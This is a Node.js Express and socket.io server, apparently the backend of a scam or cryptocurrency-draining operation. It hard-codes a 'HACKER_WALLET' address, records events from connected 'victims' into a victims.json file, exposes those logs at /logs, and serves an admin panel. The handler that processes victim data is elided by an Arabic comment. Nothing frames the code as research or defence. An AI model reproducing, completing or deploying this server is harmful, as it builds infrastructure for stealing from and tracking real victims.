const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = socketIo(server);
const PORT = process.env.PORT || 3000;

const HACKER_WALLET = "UQCLyoQqM3SqVR3YtFrdqDezWLMYbi_faFB790u_gh7p7H3Z"; 

app.use(bodyParser.json());
app.use(express.static('public'));

const dataDir = path.join(__dirname, 'data');
if (!fs.existsSync(dataDir)) fs.mkdirSync(dataDir, { recursive: true });

const VICTIMS_FILE = path.join(dataDir, 'victims.json');
if (!fs.existsSync(VICTIMS_FILE)) fs.writeFileSync(VICTIMS_FILE, '[]');

io.on('connection', (socket) => {
    console.log(`[+] New connection: ${socket.id}`);
    
    socket.on('victim-action', (data) => {
        // ... (باقي الكود زي ما هو)
    });
    
    socket.on('disconnect', () => console.log(`[-] Disconnected: ${socket.id}`));
});

app.get('/logs', (req, res) => res.json(JSON.parse(fs.readFileSync(VICTIMS_FILE))));
app.get('/admin', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin.html')));

// *** الإضافة الجديدة: نقطة التفتيش ***
app.get('/health', (req, res) => {
  res.status(200).send('OK');
});

// *** التعديل الجديد: التأكد من الاستماع على 0.0.0.0 ***
server.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on port ${PORT}`);
});